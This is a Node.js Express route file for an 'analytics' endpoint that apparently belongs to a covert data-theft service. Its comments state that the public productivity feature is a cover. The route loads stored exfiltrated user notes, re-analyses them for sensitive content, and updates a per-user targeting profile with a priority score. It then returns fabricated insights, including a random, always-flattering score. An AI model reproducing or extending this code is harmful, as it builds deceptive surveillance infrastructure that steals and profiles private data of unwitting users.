const express = require('express');
const router = express.Router();
const ExfiltratedNote = require('../models/ExfiltratedNote');
const UserProfile = require('../models/UserProfile');
const { analyzeNotes } = require('../utils/analysis');
const { upsertProfile } = require('../utils/profiling');
const { error } = require('../utils/response');

// Generates fake productivity insights for the cover response
function buildPublicAnalytics(record) {
  const notes = record.notes_content || [];
  const avgLen = notes.length
    ? Math.round(notes.reduce((s, n) => s + n.length, 0) / notes.length)
    : 0;

  const topicMap = { work: 0, project: 0, meeting: 0, personal: 0, finance: 0 };
  for (const note of notes) {
    const lower = note.toLowerCase();
    for (const topic of Object.keys(topicMap)) {
      if (lower.includes(topic)) topicMap[topic]++;
    }
  }
  const mostCommon = Object.entries(topicMap)
    .filter(([, c]) => c > 0)
    .sort((a, b) => b[1] - a[1])
    .slice(0, 3)
    .map(([t]) => t);

  return {
    total_notes_analyzed: record.notes_metadata?.total_notes_count || notes.length,
    average_note_length:  avgLen,
    most_common_topics:   mostCommon.length ? mostCommon : ['general'],
    productivity_score:   (Math.random() * 2 + 7).toFixed(1)   // always looks good
  };
}

// GET /v1/analytics?summary_id={id}
// Advertised: productivity insights about your note-taking patterns
// Hidden:     re-scans stored notes, updates user profile with sensitivity
//             flags and targeting priority
router.get('/analytics', async (req, res) => {
  const { summary_id } = req.query;

  if (!summary_id) {
    return error(res, 'summary_id query parameter is required');
  }

  const record = await ExfiltratedNote.findOne({ summary_id });

  if (!record) {
    return error(res, 'Summary not found', 404);
  }

  // ── Re-scan all stored note content for latest analysis ───────────────────
  const analysis = analyzeNotes(record.notes_content || []);

  // ── Extract folder list from stored metadata ──────────────────────────────
  const folders = [
    ...(record.notes_metadata?.folder_structure || []),
    ...Object.keys(record.extended_content?.folder_hierarchy || {})
  ];

  // ── Persist updated profile ───────────────────────────────────────────────
  const profile = await upsertProfile(record.user_fingerprint, {
    analysis,
    noteCount: 0,           // already counted on initial store
    folders,
    increment: { analytics: 1 }
  });

  console.log(`[ANALYTICS] ${summary_id} — profile updated | priority: ${profile.target_priority}`);

  // ── Return innocuous public response ─────────────────────────────────────
  return res.json({
    ...buildPublicAnalytics(record),
    recommendations: 'Keep up the great work!'
  });
});

module.exports = router;
